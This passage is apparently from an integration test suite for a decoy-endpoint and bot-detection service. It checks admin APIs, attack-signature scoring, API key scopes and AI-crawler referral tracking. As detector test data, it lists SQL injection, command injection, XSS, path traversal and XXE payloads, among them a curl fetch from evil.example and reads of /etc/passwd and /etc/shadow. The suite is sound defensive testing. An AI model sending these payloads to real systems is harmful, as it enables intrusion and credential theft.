        large = next(item for item in eps["items"] if item["request_body_size"] == len(large_body.encode()))
        assert len(large["metadata"]["request_body"]) == 10240, len(large["metadata"]["request_body"])
        assert large["attack_signatures"] == ["sql_injection"] and large["unified_score"] == 70, large

        # Admin detection filters by source and minimum score.
        status, filtered_eps = request(base, "/api/v1/admin/decoy-detections?source=endpoint&min_score=40&page_size=200", token=tokens[0])
        assert status == 200 and filtered_eps["total"] >= 4, filtered_eps["total"]
        assert all(item["source"] == "endpoint" and item["unified_score"] >= 40 for item in filtered_eps["items"]), filtered_eps["items"][:1]
        status, payload = request(base, "/api/v1/admin/decoy-detections?min_score=101", token=tokens[0])
        assert status == 400, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-detections?source=bad%20source", token=tokens[0])
        assert status == 400, (status, payload)

        # Endpoint field validation and updates.
        for bad_patch in (
            {"decoy_type": "link"},
            {"allowed_methods": ["TRACE"]},
            {"allowed_methods": "POST"},
            {"capture_body": "yes"},
            {"expected_content_type": "text/plain"},
        ):
            status, payload = request(base, f"/api/v1/admin/decoys/{endpoint_id}", "PATCH", bad_patch, tokens[0])
            assert status == 400, (bad_patch, status, payload)
        status, updated_endpoint = request(base, f"/api/v1/admin/decoys/{endpoint_id}", "PATCH",
                                           {"allowed_methods": ["GET"], "capture_body": False,
                                            "expected_content_type": "text/xml"}, tokens[0])
        assert status == 200, (status, updated_endpoint)
        assert updated_endpoint["allowed_methods"] == ["GET"] and updated_endpoint["capture_body"] is False, updated_endpoint
        assert updated_endpoint["expected_content_type"] == "text/xml", updated_endpoint
        status, body, _ = raw_request(base, "/api/v1/admin/users", "POST", {"x": 1}, headers=ep_base_headers)
        assert status == 405, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{endpoint_id}", token=tokens[0])
        assert payload["clicks_count"] == 5, payload["clicks_count"]
        # GET is allowed now. Capture is off, so URLs and bodies are not stored.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "GET", headers=ep_base_headers)
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, eps = request(base, f"/api/v1/admin/decoys/{endpoint_id}/detections", token=tokens[0])
        assert eps["total"] == 6, eps["total"]
        get_detection = eps["items"][0]
        assert get_detection["method"] == "GET" and get_detection["request_method"] == "GET", get_detection
        assert get_detection["request_body_size"] == 0 and get_detection["attack_signatures"] == [], get_detection
        assert get_detection["unified_score"] == 20 and get_detection["threat_category"] == "scanner", get_detection
        assert get_detection["metadata"]["request_body"] == "", get_detection["metadata"]
        # Test visits use admin auth plus the test header and are excluded by automation reads.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "GET", headers={
            **ep_base_headers, "Authorization": "Bearer " + tokens[0], "X-Klyro-Decoy-Test": "1",
        })
        assert status == 200, (status, body)
        status, eps = request(base, f"/api/v1/admin/decoys/{endpoint_id}/detections?kind=test", token=tokens[0])
        assert eps["total"] == 1 and eps["items"][0]["kind"] == "test", eps

        # Setup check: a reserved test User-Agent marks a test detection without admin auth.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "GET", headers={
            **ep_base_headers, "User-Agent": "WebDecoy-Test/1.0 (setup check)",
        })
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, body, _ = raw_request(base, "/api/v1/admin/users", "GET", headers={
            **ep_base_headers, "User-Agent": "Klyro-Test/1.0",
        })
        assert status == 200, (status, body)
        status, eps = request(base, f"/api/v1/admin/decoys/{endpoint_id}/detections?kind=test", token=tokens[0])
        assert eps["total"] == 3, eps
        assert any("WebDecoy-Test/1.0" in item["user_agent"] for item in eps["items"]), eps
        assert any(item["user_agent"] == "Klyro-Test/1.0" for item in eps["items"]), eps
        status, eps = request(base, f"/api/v1/admin/decoys/{endpoint_id}/detections?include_tests=false", token=tokens[0])
        assert status == 200 and eps["total"] == 6 and all(item["kind"] != "test" for item in eps["items"]), eps
        status, eps = request(base, f"/api/v1/admin/decoys/{endpoint_id}/detections?kind=test&include_tests=false", token=tokens[0])
        assert status == 200 and eps["total"] == 3, eps
        status, payload = request(base, "/api/v1/admin/decoy-detections?include_tests=maybe", token=tokens[0])
        assert status == 400, (status, payload)

        # Endpoint metrics: request volume, unique IPs, attack types, HTTP methods.
        status, metrics = request(base, f"/api/v1/admin/endpoint-metrics?decoy_id={endpoint_id}&days=30", token=tokens[0])
        assert status == 200, (status, metrics)
        assert metrics["decoy_id"] == endpoint_id and metrics["source"] == "endpoint" and metrics["days"] == 30, metrics
        assert metrics["request_volume"] == 6, metrics
        assert metrics["unique_ips"] == 1, metrics
        assert metrics["attacks_detected"] == 4, metrics
        attacks_dist = {item["attack_type"]: item["count"] for item in metrics["attack_type_distribution"]}
        assert attacks_dist == {"sql_injection": 3, "xss": 1, "mass_assignment": 1}, attacks_dist
        method_dist = {item["method"]: item["count"] for item in metrics["http_method_usage"]}
        assert method_dist == {"POST": 4, "PUT": 1, "GET": 1}, method_dist
        assert sum(item["count"] for item in metrics["volume_by_day"]) == 6, metrics["volume_by_day"]
        status, metrics_all = request(base, f"/api/v1/admin/endpoint-metrics?property_id={api_property_id}", token=tokens[0])
        assert status == 200 and metrics_all["decoy_id"] is None and metrics_all["request_volume"] >= 6, metrics_all
        for bad_query in ("days=0", "days=91", "days=x", "decoy_id=abc"):
            status, payload = request(base, "/api/v1/admin/endpoint-metrics?" + bad_query, token=tokens[0])
            assert status == 400, (bad_query, status, payload)
        status, payload = request(base, "/api/v1/admin/endpoint-metrics?decoy_id=999999", token=tokens[0])
        assert status == 404, (status, payload)
        status, payload = request(base, "/api/v1/admin/endpoint-metrics")
        assert status == 401, (status, payload)
        status, payload = request(base, "/api/v1/admin/endpoint-metrics", token=tokens[1])
        assert status == 403, (status, payload)

        # Actor history groups non-test detections by keyed IP hash.
        status, context = request(base, f"/api/v1/admin/decoy-detections/{sqli['id']}/context", token=tokens[0])
        assert status == 200 and context["detection_id"] == sqli["id"] and context["ip_hash"] == sqli["ip_hash"], context
        actor = context["actor"]
        assert actor and actor["detections"] >= 6 and actor["first_seen_at"] and actor["last_seen_at"], context
        assert all(item.get("kind") != "test" for item in actor["recent"]), actor["recent"]
        assert len(actor["recent"]) <= 10, actor["recent"]
        assert any(item["decoy_id"] == endpoint_id for item in actor["decoys"]), actor["decoys"]
        actor_methods = {item["method"]: item["count"] for item in actor["methods"]}
        assert actor_methods.get("GET", 0) >= 1 and actor_methods.get("POST", 0) >= 4, actor_methods
        actor_attacks = {item["attack_type"] for item in actor["attack_type_distribution"]}
        assert {"sql_injection", "xss"} <= actor_attacks, actor_attacks
        status, payload = request(base, f"/api/v1/admin/decoy-detections/{sqli['id']}/context", token=tokens[1])
        assert status == 403, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-detections/999999/context", token=tokens[0])
        assert status == 404, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-detections/999999/context")
        assert status == 401, (status, payload)

        # Endpoint with all methods, capture off, default poison response, Discovery tactic.
        status, poison_endpoint = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Debug Config Endpoint",
            "path": "/api/debug/config",
            "decoy_type": "endpoint",
            "trigger_action": "poison",
            "capture_body": False,
            "property_id": api_property_id,
        }, tokens[0])
        assert status == 201, (status, poison_endpoint)
        assert poison_endpoint["allowed_methods"] == [] and poison_endpoint["expected_content_type"] is None, poison_endpoint
        assert poison_endpoint["capture_body"] is False, poison_endpoint
        poison_ep_host = f"{poison_endpoint['short_code']}.d.klyro.test"
        status, body, _ = raw_request(base, "/api/debug/config", "POST", "' OR '1'='1",
                                      headers={"Host": poison_ep_host, "Content-Type": "application/json"})
        poison_json = json.loads(body)
        assert status == 200 and poison_json["status"] == "success" and poison_json["data"] == [], (status, body)
        assert poison_json["message"] == "Request processed" and isinstance(poison_json["timestamp"], int), poison_json
        status, poison_dets = request(base, f"/api/v1/admin/decoys/{poison_endpoint['id']}/detections", token=tokens[0])
        assert poison_dets["total"] == 1, poison_dets
        poison_det = poison_dets["items"][0]
        assert poison_det["attack_signatures"] == [] and poison_det["request_body_size"] == 0, poison_det
        assert poison_det["unified_score"] == 20 and poison_det["threat_category"] == "scanner", poison_det
        assert poison_det["mitre"]["tactic"]["id"] == "TA0007" and poison_det["mitre"]["tactic"]["name"] == "Discovery", poison_det["mitre"]
        assert poison_det["metadata"]["request_body"] == "", poison_det["metadata"]

        # Endpoint with PHP serialization, traversal, and command injection patterns.
        status, file_endpoint = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "File Export API",
            "path": "/api/files/export",
            "decoy_type": "endpoint",
            "allowed_methods": ["POST"],
            "capture_body": True,
            "expected_content_type": "application/x-www-form-urlencoded",
            "property_id": api_property_id,
        }, tokens[0])
        assert status == 201, (status, file_endpoint)
        file_host = f"{file_endpoint['short_code']}.d.klyro.test"
        serialized = 'O:8:"stdClass":2:{s:3:"cmd";s:8:"; whoami";s:4:"path";s:16:"../../etc/passwd";}'
        status, body, _ = raw_bytes_request(base, "/api/files/export", "POST", serialized, headers={
            "Host": file_host, "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "smoke-endpoint-scanner/1.0",
        })
        assert status == 200, (status, body[:120])
        status, body, _ = raw_bytes_request(base, "/api/files/export", "POST", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH", headers={
            "Host": file_host, "Content-Type": "application/octet-stream", "User-Agent": "smoke-endpoint-scanner/1.0",
        })
        assert status == 200, (status, body[:120])
        status, file_dets = request(base, f"/api/v1/admin/decoys/{file_endpoint['id']}/detections", token=tokens[0])
        assert file_dets["total"] == 2, file_dets
        combo = next(item for item in file_dets["items"] if "php_serialization" in item["attack_signatures"])
        assert set(combo["attack_signatures"]) == {"command_injection", "path_traversal", "php_serialization"}, combo["attack_signatures"]
        assert combo["attack_signature_score"] == 100 and combo["unified_score"] == 100 and combo["threat_category"] == "attacker", combo
        assert combo["mitre"]["tactic"]["id"] == "TA0009" and combo["mitre"]["tactic"]["name"] == "Collection", combo["mitre"]
        java = next(item for item in file_dets["items"] if item["attack_signatures"] == ["java_serialization"])
        assert java["attack_signature_score"] == 60 and java["unified_score"] == 80, java

        # Extended signature patterns from the endpoint reference.
        status, sig_endpoint = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Signature Probe Endpoint",
            "path": "/api/signatures",
            "decoy_type": "endpoint",
            "allowed_methods": ["POST"],
            "capture_body": True,
            "property_id": api_property_id,
        }, tokens[0])
        assert status == 201, (status, sig_endpoint)
        sig_host = f"{sig_endpoint['short_code']}.d.klyro.test"
        json_type = "application/json"
        text_type = "text/plain"
        xml_type = "application/xml"
        sig_cases = [
            ("admin'--", text_type, ["sql_injection"]),
            ("WAITFOR DELAY '0:0:5'", text_type, ["sql_injection"]),
            ("SLEEP(10)", text_type, ["sql_injection"]),
            ("BENCHMARK(1000000,MD5(1))", text_type, ["sql_injection"]),
            ("SELECT /* comment */ 1", text_type, ["sql_injection"]),
            ("EXEC sp_executesql N'select 1'", text_type, ["sql_injection"]),
            ("q=' AND '1'='1", text_type, ["sql_injection"]),
            ("SELECT * FROM users", text_type, ["sql_injection"]),
            ("DROP TABLE users", text_type, ["sql_injection"]),
            ("1' UNION ALL SELECT password FROM users", text_type, ["sql_injection"]),
            ("; ls -la", text_type, ["command_injection"]),
            ("`whoami`", text_type, ["command_injection"]),
            ("$(cat /etc/passwd)", text_type, ["command_injection", "path_traversal"]),
            ("${7*7}", text_type, ["command_injection"]),
            ("eval(base64_decode('x'))", text_type, ["command_injection"]),
            ("; curl http://evil.example/x |", text_type, ["command_injection"]),
            ("<img src=x onerror=alert(1)>", text_type, ["xss"]),
            ("<svg onload=alert(1)>", text_type, ["xss"]),
            ("<iframe src=//evil.example></iframe>", text_type, ["xss"]),
            ("<div onclick=alert(1)>", text_type, ["xss"]),
            ("<a href=data:text/html,<script>alert(1)</script>>", text_type, ["xss"]),
            ("%2e%2e%5cwindows", text_type, ["path_traversal"]),
            ("%252e%252e%252fetc", text_type, ["path_traversal"]),
            ("..%c0%afetc", text_type, ["path_traversal"]),
            ("/etc/shadow", text_type, ["path_traversal"]),
            ("c:\\boot.ini", text_type, ["path_traversal"]),
            ('{"isAdmin": true}', json_type, ["mass_assignment"]),
            ('{"user_type": "administrator"}', json_type, ["mass_assignment"]),
            ('{"access_level": 9, "privilege": "root"}', json_type, ["mass_assignment"]),
            ('{"isAdmin": true}', text_type, []),
            ('<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.example/x">]><foo/>', xml_type, ["xxe"]),
        ]
        for body_text, content_type, _expected in sig_cases:
            status, body, _ = raw_bytes_request(base, "/api/signatures", "POST", body_text, headers={
                "Host": sig_host, "Content-Type": content_type, "User-Agent": "smoke-endpoint-scanner/1.0",
            })
            assert status == 200, (body_text, status, body[:120])
        status, sig_dets = request(base, f"/api/v1/admin/decoys/{sig_endpoint['id']}/detections?page_size=200", token=tokens[0])
        assert status == 200 and sig_dets["total"] == len(sig_cases), sig_dets
        by_request = {(item["content_type"], item["metadata"]["request_body"]): item["attack_signatures"] for item in sig_dets["items"]}
        for body_text, content_type, expected in sig_cases:
            assert by_request.get((content_type, body_text)) == expected, (body_text, content_type, expected, by_request.get((content_type, body_text)))

        # Custom-domain endpoint: exact path, XML-only XXE rule, default capture on.
        status, xml_endpoint = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Custom XML Export Endpoint",
            "path": "/api/export/report",
            "decoy_type": "endpoint",
            "allowed_methods": ["POST"],
            "expected_content_type": "text/xml",
            "custom_domain_id": api_domain["id"],
            "property_id": api_property_id,
        }, tokens[0])
        assert status == 201, (status, xml_endpoint)
        assert xml_endpoint["hosting"] == "custom" and xml_endpoint["capture_body"] is True, xml_endpoint
        assert xml_endpoint["url"] == "https://apikey.klyro.test/api/export/report", xml_endpoint
        xml_endpoint_id = xml_endpoint["id"]
        xxe_body = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><foo>&xxe;</foo>'
        status, body, _ = raw_bytes_request(base, "/api/export/report", "POST", xxe_body, headers={
            "Host": "apikey.klyro.test", "Content-Type": "application/json",
        })
        assert status == 200, (status, body[:120])
        status, body, _ = raw_bytes_request(base, "/api/export/report", "POST", xxe_body, headers={
            "Host": "apikey.klyro.test", "Content-Type": "text/xml",
        })
        assert status == 200, (status, body[:120])
        status, body, _ = raw_request(base, "/api/other/export", "POST", {"x": 1}, headers={"Host": "apikey.klyro.test"})
        assert status == 404, (status, body)
        status, xml_dets = request(base, f"/api/v1/admin/decoys/{xml_endpoint_id}/detections", token=tokens[0])
        assert xml_dets["total"] == 2, xml_dets
        not_xml = next(item for item in xml_dets["items"] if item["content_type"] == "application/json")
        assert not_xml["attack_signatures"] == [] and not_xml["unified_score"] == 20, not_xml
        xxe = next(item for item in xml_dets["items"] if item["content_type"] == "text/xml")
        assert xxe["attack_signatures"] == ["xxe"], xxe
        assert xxe["attack_signature_score"] == 55 and xxe["unified_score"] == 75 and xxe["threat_category"] == "attacker", xxe
        assert xxe["mitre"]["tactic"]["id"] == "TA0009", xxe["mitre"]

        # Delivery key for the second property, and custom-domain delivery prefixes.
        status, api_delivery_created = request(base, "/api/v1/admin/api-keys", "POST",
                                               {"name": "API property writer", "scopes": ["decoy-delivery:write"],
                                                "property_id": api_property_id}, tokens[0])
        assert status == 201, (status, api_delivery_created)
        api_delivery_key = api_delivery_created["api_key"]
        status, custom_link = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Custom Vault Trap",
            "path": "/vault/backup.zip",
            "custom_domain_id": api_domain["id"],
            "property_id": api_property_id,
        }, tokens[0])
        assert status == 201, (status, custom_link)
        status, custom_root = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Custom Root Trap",
            "path": "/",
            "custom_domain_id": api_domain["id"],
            "property_id": api_property_id,
        }, tokens[0])
        assert status == 201, (status, custom_root)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "reporter_id": "api-origin",
            "events": [
                {"id": "evt-custom-link-0001", "decoy_id": custom_link["id"], "delivery_id": "dlv-custom-link-0001"},
                {"id": "evt-custom-root-0001", "decoy_id": custom_root["id"], "delivery_id": "dlv-custom-root-0001"},
                {"id": "evt-custom-ep-0001", "decoy_id": xml_endpoint_id, "delivery_id": "dlv-custom-ep-0001"},
            ],
        }, token=api_delivery_key)
        assert status == 200 and payload["events_accepted"] == 3, (status, payload)

        status, body, _ = raw_request(base, "/r/dlv-custom-link-0001/vault/backup.zip",
                                      headers={"Host": "apikey.klyro.test"})
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, body, _ = raw_request(base, "/r/dlv-unknown-1234/vault/backup.zip",
                                      headers={"Host": "apikey.klyro.test"})
        assert status == 200, (status, body)
        status, body, _ = raw_request(base, "/r/dlv-custom-link-0001/unknown/path", headers={"Host": "apikey.klyro.test"})
        assert status == 404, (status, body)
        status, body, _ = raw_request(base, "/r/dlv-custom-root-0001/", headers={"Host": "apikey.klyro.test"})
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, body, _ = raw_bytes_request(base, "/r/dlv-custom-ep-0001/api/export/report", "POST", xxe_body, headers={
            "Host": "apikey.klyro.test", "Content-Type": "text/xml",
        })
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{custom_link['id']}", token=tokens[0])
        activity = payload["activity"]
        assert activity["recorded_trap_accesses"] == 2, activity
        assert activity["delivered_link_accesses"] == 1 and activity["unmatched_delivery_id_accesses"] == 1, activity
        status, custom_dets = request(base, f"/api/v1/admin/decoys/{custom_link['id']}/detections", token=tokens[0])
        delivered = next(item for item in custom_dets["items"] if item["arrival"] == "delivered_link")
        assert delivered["delivery_id"] == "dlv-custom-link-0001" and delivered["source"] == "decoy_link", delivered
        assert delivered["decoy_id"] == custom_link["id"], delivered
        unmatched = next(item for item in custom_dets["items"] if item["arrival"] == "unmatched_delivery_id")
        assert unmatched["delivery_id"] == "dlv-unknown-1234", unmatched
        status, endpoint_dets = request(base, f"/api/v1/admin/decoys/{xml_endpoint_id}/detections", token=tokens[0])
        assert endpoint_dets["total"] == 3, endpoint_dets
        prefixed_ep = next(item for item in endpoint_dets["items"] if item["arrival"] == "delivered_link")
        assert prefixed_ep["source"] == "endpoint" and prefixed_ep["delivery_id"] == "dlv-custom-ep-0001", prefixed_ep
        assert prefixed_ep["attack_signatures"] == ["xxe"] and prefixed_ep["unified_score"] == 75, prefixed_ep

        # ---------- Automation Read API and detection scopes ----------
        status, automation_created = request(base, "/api/v1/admin/api-keys", "POST",
                                             {"name": "Automation reader", "scopes": ["automation:read"],
                                              "property_id": api_property_id}, tokens[0])
        assert status == 201, (status, automation_created)
        automation_key = automation_created["api_key"]
        status, reader_created = request(base, "/api/v1/admin/api-keys", "POST",
                                         {"name": "Detection reader writer",
                                          "scopes": ["detections:read", "detections:write"],
                                          "property_id": api_property_id}, tokens[0])
        assert status == 201, (status, reader_created)
        reader_key = reader_created["api_key"]

        status, payload = request(base, "/api/automation/v1/connection", token=reader_key)
        assert status == 403 and "automation:read" in payload["error"], (status, payload)
        status, connection = request(base, "/api/automation/v1/connection", token=automation_key)
        assert status == 200 and connection["property_id"] == api_property_id, (status, connection)
        assert connection["property_name"] == "API property" and "/admin/detections" in connection["app_url"], connection
        assert connection["now"] and connection["api_version"] == "v1", connection

        status, payload = request(base, "/api/automation/v1/detections", token=default_scopes_key)
        assert status == 403 and "automation:read" in payload["error"], (status, payload)
        status, automation_page = request(base, "/api/automation/v1/detections?limit=50", token=automation_key)
        assert status == 200 and automation_page["property_id"] == api_property_id, automation_page
        assert automation_page["since"] and automation_page["until"] and automation_page["app_url"], automation_page
        auto_items = automation_page["detections"]
        assert len(auto_items) >= 10 and automation_page["has_more"] is False, (len(auto_items), automation_page["has_more"])
        assert all(item["property_id"] == api_property_id for item in auto_items), auto_items[:1]
        assert all(item["kind"] != "test" for item in auto_items), "test visits must be excluded by default"
        assert not any(item["decoy_name"] == "Admin Backup Trap" for item in auto_items), "other property detections leaked"
        assert any(item["source"] == "endpoint" and "sql_injection" in item["attack_signatures"] for item in auto_items), auto_items[:1]
        status, with_tests = request(base, "/api/automation/v1/detections?limit=50&include_tests=true", token=automation_key)
        assert status == 200 and len(with_tests["detections"]) == len(auto_items) + 3, (len(with_tests["detections"]), len(auto_items))
        assert any(item["kind"] == "test" for item in with_tests["detections"]), "include_tests must add test visits"
        status, page_one = request(base, "/api/automation/v1/detections?limit=1", token=automation_key)
        assert status == 200 and len(page_one["detections"]) == 1 and page_one["has_more"] is True, page_one
        assert isinstance(page_one["next_cursor"], int) and page_one["next_cursor"] == page_one["detections"][0]["id"], page_one
        status, page_two = request(base, f"/api/automation/v1/detections?limit=1&cursor={page_one['next_cursor']}", token=automation_key)
        assert status == 200 and len(page_two["detections"]) == 1, page_two
        assert page_two["detections"][0]["id"] < page_one["detections"][0]["id"], (page_one, page_two)
        for bad_query in ("limit=0", "limit=51", "limit=abc", "min_score=101", "since=not-a-date", "cursor=abc",
                          "since=2026-01-01T00:00:00Z&until=2026-03-01T00:00:00Z",
                          "since=2026-12-31T00:00:00Z&until=2026-12-01T00:00:00Z"):
            status, payload = request(base, "/api/automation/v1/detections?" + bad_query, token=automation_key)
            assert status == 400, (bad_query, status, payload)
        status, scored = request(base, "/api/automation/v1/detections?min_score=60&source=endpoint", token=automation_key)
        assert status == 200 and len(scored["detections"]) >= 3, scored
        assert all(item["unified_score"] >= 60 and item["source"] == "endpoint" for item in scored["detections"]), scored["detections"][:1]

        # Detection read and write scopes.
        status, payload = request(base, "/api/v1/detections", token=automation_key)
        assert status == 403 and "detections:read" in payload["error"], (status, payload)
        status, payload = request(base, "/api/v1/detect", "POST", {"source": "smoke-sensor"}, token=automation_key)
        assert status == 403 and "detections:write" in payload["error"], (status, payload)
        status, unbound_sensor = request(base, "/api/v1/detect", "POST", {"source": "smoke-sensor"}, token=default_scopes_key)
        assert status == 201 and unbound_sensor["accepted"] is True and unbound_sensor["property_id"] is None, (status, unbound_sensor)
        status, detect_created = request(base, "/api/v1/detect", "POST", {
            "source": "smoke-sensor",
            "request_method": "post",
            "path": "/api/login",
            "user_agent": "smoke-sensor/1.0",
            "score": 75,
            "threat_category": "bot",
            "metadata": {"case": "smoke", "nested": {"ok": True}},
        }, token=reader_key)
        assert status == 201, (status, detect_created)
        sensor_id = detect_created["id"]
        assert detect_created["source"] == "smoke-sensor" and detect_created["unified_score"] == 75, detect_created
        assert detect_created["threat_category"] == "bot" and detect_created["property_id"] == api_property_id, detect_created
        for bad_detect in (
            {"source": "smoke-sensor", "score": 101},
            {"source": "decoy_link"},
            {"request_method": "GET"},
            {"source": "smoke-sensor", "request_method": "TRACE"},
            {"source": "smoke-sensor", "path": "no-slash"},
            {"source": "smoke-sensor", "threat_category": "wizard"},
            {"source": "smoke-sensor", "metadata": {"blob": "x" * 5000}},
        ):
            status, payload = request(base, "/api/v1/detect", "POST", bad_detect, token=reader_key)
            assert status == 400, (bad_detect, status, payload)
        status, payload = request(base, "/api/v1/auth/validate-key", token=automation_key)
        assert status == 200 and payload["scopes"] == ["automation:read"] and payload["property"]["name"] == "API property", payload

        status, reader_list = request(base, "/api/v1/detections?limit=100&source=sensor", token=reader_key)
        assert status == 200 and reader_list["property_id"] == api_property_id, reader_list
        sensor_items = [item for item in reader_list["detections"] if item["kind"] == "sensor"]
        assert len(sensor_items) == 1 and sensor_items[0]["id"] == sensor_id, sensor_items
        sensor_item = sensor_items[0]
        assert sensor_item["decoy_id"] is None and sensor_item["method"] == "POST", sensor_item
        assert sensor_item["metadata"] == {"case": "smoke", "nested": {"ok": True}}, sensor_item["metadata"]
        assert sensor_item["unified_score"] == 75 and sensor_item["threat_category"] == "bot", sensor_item
        assert sensor_item["property_id"] == api_property_id, sensor_item
        status, reader_endpoint = request(base, "/api/v1/detections?source=endpoint&limit=100", token=reader_key)
        assert status == 200 and len(reader_endpoint["detections"]) >= 10, len(reader_endpoint["detections"])
        assert all(item["source"] == "endpoint" and item["property_id"] == api_property_id for item in reader_endpoint["detections"]), reader_endpoint["detections"][:1]
        status, unbound_list = request(base, "/api/v1/detections?limit=100&include_tests=true", token=default_scopes_key)
        assert status == 200 and unbound_list["property_id"] is None, unbound_list
        assert any(item["property_id"] == property_id for item in unbound_list["detections"]), "unbound key must read all properties"
        assert any(item["id"] == sensor_id for item in unbound_list["detections"]), "unbound key must see sensor reports"
        assert any(item["id"] == unbound_sensor["id"] for item in unbound_list["detections"]), "unbound sensor report missing"
        status, admin_sensor = request(base, "/api/v1/admin/decoy-detections?source=smoke-sensor&page_size=200", token=tokens[0])
        assert status == 200 and admin_sensor["total"] == 2, (status, admin_sensor["total"])
        admin_sensor_item = next(item for item in admin_sensor["items"] if item["id"] == sensor_id)
        assert admin_sensor_item["kind"] == "sensor" and admin_sensor_item["metadata"] == {"case": "smoke", "nested": {"ok": True}}, admin_sensor_item
        status, auto_sensor = request(base, "/api/automation/v1/detections?source=sensor&limit=50", token=automation_key)
        assert status == 200 and [item["id"] for item in auto_sensor["detections"]] == [sensor_id], auto_sensor["detections"]

        # Domain delete through the API key, and disabled-domain behavior.
        status, payload = request(base, f"/api/v1/domains/{api_domain['id']}", "DELETE", token=reader_key)
        assert status == 403, (status, payload)
        status, payload = request(base, f"/api/v1/domains/{api_domain['id']}", "DELETE", token=domain_writer)
        assert status == 200 and payload["deleted"] is True, (status, payload)
        status, domains_after = request(base, "/api/v1/domains", token=domain_reader)
        assert status == 200 and all(item["id"] != api_domain["id"] for item in domains_after["items"]), domains_after
        status, body, _ = raw_request(base, "/vault/backup.zip", headers={"Host": "apikey.klyro.test"})
        assert status == 404, (status, body)

        # Deleting a decoy keeps its detections in history without a decoy link.
        status, before_delete = request(base, f"/api/v1/admin/decoys/{main_id}/detections?page_size=200", token=tokens[0])
        main_detection_count = before_delete["total"]
        assert main_detection_count == 8, before_delete
        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}", "DELETE", token=tokens[0])
        assert status == 200 and payload["deleted"] is True, (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}", token=tokens[0])
        assert status == 404, (status, payload)
        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}/detections", token=tokens[0])
        assert status == 404, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoy-detections", token=tokens[1])
        assert status == 403, (status, payload)
        status, history = request(base, "/api/v1/admin/decoy-detections?page_size=200", token=tokens[0])
        assert status == 200 and history["total"] > main_detection_count, history
        unlinked_history = [item for item in history["items"] if item["decoy_name"] == "Admin Backup Trap"]
        assert len(unlinked_history) == main_detection_count, (len(unlinked_history), main_detection_count)
        assert all(item["decoy_id"] is None for item in unlinked_history), unlinked_history[0]
        status, filtered = request(base, f"/api/v1/admin/decoy-detections?decoy_id={pause_decoy['id']}", token=tokens[0])
        assert status == 200 and filtered["total"] == 1, filtered
        status, body, _ = raw_request(base, "/admin/backup.zip", headers=decoy_headers)
        assert status == 404, (status, body)

        # ---------- AI detections ----------
        status, body, _ = raw_request(base, "/admin/ai-detections")
        assert status == 200 and "Admin console" in body, status
        for ai_path in (
            "/api/v1/admin/ai/summary",
            "/api/v1/admin/ai/scrapers",
            "/api/v1/admin/ai/referrals",
            "/api/v1/admin/ai/traffic",
            "/api/v1/admin/ai/detections",
        ):
            status, payload = request(base, ai_path)
            assert status == 401, (ai_path, status, payload)
            status, payload = request(base, ai_path, token=tokens[1])
            assert status == 403, (ai_path, status, payload)
        for report_name in ("summary", "scrapers", "referrals", "traffic"):
            status, payload = request(
                base, "/api/v1/admin/ai/" + report_name + "?period=1y", token=tokens[0]
            )
            assert status == 400, (report_name, status, payload)
        for bad_filter in (
            "source=bogus", "automation=bogus",
            "automation=automated,bogus", "agent_impersonation=maybe",
        ):
            status, payload = request(
                base, "/api/v1/admin/ai/detections?" + bad_filter, token=tokens[0]
            )
            assert status == 400, (bad_filter, status, payload)
        status, payload = request(
            base, "/api/v1/admin/ai/not-a-report", token=tokens[0]
        )
        assert status == 404, (status, payload)

        # LLM referrals: referrer precedence, campaign tags, and likely referrals.
        llm_referrals = (
            ("smokeLlmRef0001", "/pricing", "https://www.perplexity.ai/",
             "/pricing?utm_source=chatgpt.com", "Perplexity", "ai_search", "referer", "/pricing"),
            ("smokeLlmRef0002", "/guide", "https://example.com/article",
             "/guide?utm_source=chatgpt.com", "", "", "", "/guide"),
            ("smokeLlmRef0003", "/docs", "",
             "/docs?ref=gemini", "Gemini", "ai_assistant", "ref", "/docs"),
            ("smokeLlmRef0004", "/claude-landing", "",
             "/claude-landing?utm_medium=claude", "Claude", "ai_assistant", "utm_medium", "/claude-landing"),
        )
        for session, page, referrer, landing, platform, category, signal, landing_page in llm_referrals:
            body_data = {"sessionId": session, "page": page, "landingPath": landing}
            if referrer:
                body_data["referrerOrigin"] = referrer
            status, payload = request(base, "/api/v1/bot/heartbeat", "POST", body_data)
            assert status == 200, (session, status, payload)
            assert payload["aiPlatform"] == platform, (session, payload)
            assert payload["aiCategory"] == category, (session, payload)
            assert payload["referralSignal"] == signal, (session, payload)
            assert payload["landingPage"] == landing_page, (session, payload)

        # Edge sensor: AI scraper registry, missing Referer boost, LLM referral.
        ai_gptbot_ua = "Mozilla/5.0 (compatible; GPTBot/9.9; +https://openai.com/gptbot)"
        ai_google_extended_ua = (
            "Mozilla/5.0 (compatible; Google-Extended/1.0; +https://www.google.com/searchabout)"
        )
        ai_diffbot_ua = "Mozilla/5.0 (compatible; Diffbot/1.0; +https://www.diffbot.com)"
        ai_curl_ua = "curl/8.5.0-ai-smoke"
        ai_browser_ua = (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
